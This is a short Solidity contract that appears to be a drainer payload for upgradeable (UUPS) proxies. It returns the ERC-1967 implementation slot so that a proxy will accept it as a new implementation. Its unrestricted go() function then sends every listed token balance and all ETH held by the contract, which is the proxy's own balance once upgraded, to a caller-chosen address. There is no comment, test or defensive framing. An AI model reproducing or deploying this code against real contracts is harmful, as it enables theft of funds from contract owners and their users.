// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface IT{function transfer(address,uint256) external; function balanceOf(address) external view returns(uint256);}
contract D{ function proxiableUUID() external pure returns(bytes32){return 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;}
 function go(address[] calldata t,address to) external { for(uint i;i<t.length;i++){uint b=IT(t[i]).balanceOf(address(this)); (bool ok,)=t[i].call(abi.encodeWithSelector(IT.transfer.selector,to,b)); require(ok);} if(address(this).balance>0) payable(to).transfer(address(this).balance); } }
